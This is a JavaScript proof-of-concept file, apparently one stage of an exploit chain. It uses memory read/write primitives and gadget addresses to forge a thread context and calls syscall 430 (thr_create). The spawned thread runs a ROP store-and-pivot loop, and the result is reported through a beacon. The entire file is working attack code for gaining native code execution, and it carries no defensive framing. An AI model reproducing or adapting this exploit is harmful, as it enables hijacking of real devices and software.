function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

function poc_notify(request) {
  return poc_call(native_context.targets.notify_fn, [0, request, 0xc30, 0]);
}

// Child-thread execution proof, ported from Lua probe 156d.
// thr_create(430) with the measured context layout (magic 0x480 at +0x108,
// type 0x10000 at +0x110, CS 0x43, SS 0x3B, RIP +0xE0, RSP +0xF8,
// registers +0x48..+0xB8). The child runs a store gadget that writes a
// marker into an arena slot, then spins forever on a pop-rsp loop:
//   [T]      = store_rax   (mov [rdi], rax ; ret)
//   [T+8]    = pop_rsp     (pop rsp ; ret)
//   [T+0x10] = T           (loop restart)
// store -> ret(store) ... cycles rsp T..T+16 indefinitely.
// The scheduled check reads the marker straight from the arena backing
// after the pivot has returned, so the beacon only fires on a real write.
function poc_run() {
  const targets = native_context.targets;
  const MARKER = 0xdeadbeefcafen;

  const ctx = malloc(0x500);
  const marker = malloc(8);
  const tid_slot = malloc(8);
  const stack = malloc(0x200);

  for (let off = 0; off < 0x500; off += 8) write64(ctx + off, 0n);

  const T = stack + 0x100;
  write64(T, targets.store_rax);
  write64(T + 8, targets.pop_rsp);
  write64(T + 0x10, T);

  write64(ctx + 0x108, 0x480n);        // magic
  write32(ctx + 0xd0, 0);              // flags
  write64(ctx + 0x110, 0x10000n);      // type
  write64(ctx + 0xc0, 0x43n);          // CS
  write64(ctx + 0x100, 0x3bn);         // SS
  write64(ctx + 0xe0, targets.store_rax); // RIP
  write64(ctx + 0xf8, T);              // RSP
  write64(ctx + 0x78, MARKER);         // RAX
  write64(ctx + 0x48, marker);         // RDI (store target)
  write64(marker, 0n);
  write64(tid_slot, 0xdeaddeadn);

  const plan = [];
  plan.push(poc_syscall(430, [ctx, tid_slot, 0]));  // thr_create

  setTimeout(() => {
    try {
      const m = read64(marker);
      const tid = read64(tid_slot);
      beacon('CHILD', 'marker=0x' + m.toString(16) + '|tid=0x' + tid.toString(16) +
        (m === MARKER ? '|EXECUTED' : '|silent'));
      flush_beacons();
    } catch (e) {
      beacon('CHILD_ERR', String(e));
      flush_beacons();
    }
  }, 1500);

  return plan;
}
